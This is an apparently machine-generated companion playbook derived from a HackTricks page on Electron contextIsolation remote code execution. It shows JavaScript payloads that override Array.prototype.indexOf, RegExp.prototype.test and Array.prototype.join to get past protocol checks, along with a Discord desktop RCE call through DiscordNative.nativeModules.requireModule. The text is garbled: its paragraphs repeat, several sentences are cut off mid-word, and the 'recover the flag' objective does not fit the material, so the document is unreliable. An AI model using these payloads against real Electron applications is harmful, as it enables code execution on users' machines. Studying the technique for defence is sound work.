# Electron contextIsolation RCE via preload code

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD702FC9203AE5DE`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-preload-code.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-preload-code.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30 This code open http(s) links with default browser: Something like file:///C:/Windows/systemd32/calc.exe could be used to execute a calc, the SAFE_PROTOCOLS.indexOf is preventing it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation: As the call to SAFE_PROTOCOLS.indexOf will return 1337 always, the attacker can bypass the protection and execute the calc. Final exploit: Check the original slides for other ways to execute programs without having a prompt asking for permissions. Apparently another way to load and execute code is to access

## Concept

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30 This code open http(s) links with default browser: Something like file:///C:/Windows/systemd32/calc.exe could be used to execute a calc, the SAFE_PROTOCOLS.indexOf is preventing it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation: As the call to SAFE_PROTOCOLS.indexOf will return 1337 always, the attacker can bypass the protection and execute the calc. Final exploit: Check the original slides for other ways to execute programs without having a prompt asking for permissions. Apparently another way to load and execute code is to access

## Objective

Reproduce the documented solution for Electron contextIsolation RCE via preload code and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Example 1
- Example 1 (command 2)
- Example 2: Discord App RCE
- Example 2: Discord App RCE (command 2)

## Tools

file

## Phases

### analysis: Example 1

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30 This code open http(s) links with default browser: Something like file:///C:/Windows/systemd32/calc.exe could be used to execute a calc, the SAFE_PROTOCOLS.indexOf is preventing it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation: As the call to SAFE_PROTOCOLS.indexOf will return 1337 always, the attacker can bypass the protection and ex

Documented artifact:

Array.prototype.indexOf = function(){
    return 1337;
}

**Expected:** return 1337 always, the attacker can bypass the protection and execute the calc.

### analysis: Example 1 (command 2)

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30 This code open http(s) links with default browser: Something like file:///C:/Windows/systemd32/calc.exe could be used to execute a calc, the SAFE_PROTOCOLS.indexOf is preventing it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation: As the call to SAFE_PROTOCOLS.indexOf will return 1337 always, the attacker can bypass the protection and ex

Documented artifact:

Array.prototype.indexOf = function(){
    return 1337;
}

CLICK

**Expected:** return 1337 always, the attacker can bypass the protection and execute the calc.

### exploitation: Example 2: Discord App RCE

Example from https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1 When checking the preload scripts, I found that Discord exposes the function, which allows some allowed modules to be called via DiscordNative.nativeModules.requireModule('MODULE-NAME'), into the web page.\ Here, I couldn't use modules that can be used for RCE directly, such as _child\_process_ module, but I found a code where RCE can be achieved by overriding the JavaScript built-in methods and interfering with the execution

```javascript
RegExp.prototype.test=function(){
    return false;
}
Array.prototype.join=function(){
    return "calc";
}
DiscordNative.nativeModules.requireModule('discord_utils').getGPUDriverVersions();
```

### exploitation: Example 2: Discord App RCE (command 2)

Example from https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1 When checking the preload scripts, I found that Discord exposes the function, which allows some allowed modules to be called via DiscordNative.nativeModules.requireModule('MODULE-NAME'), into the web page.\ Here, I couldn't use modules that can be used for RCE directly, such as _child\_process_ module, but I found a code where RCE can be achieved by overriding the JavaScript built-in methods and interfering with the execution

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== 'win32') {
    return {};
  }

  const result = {};
  const nvidiaSmiPath = `${process.env['ProgramW6432']}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`;

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []));
  } catch (e) {
    result.nvidia = {error: e.toString()};
  }

  return result;
};
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-preload-code.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-preload-code.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
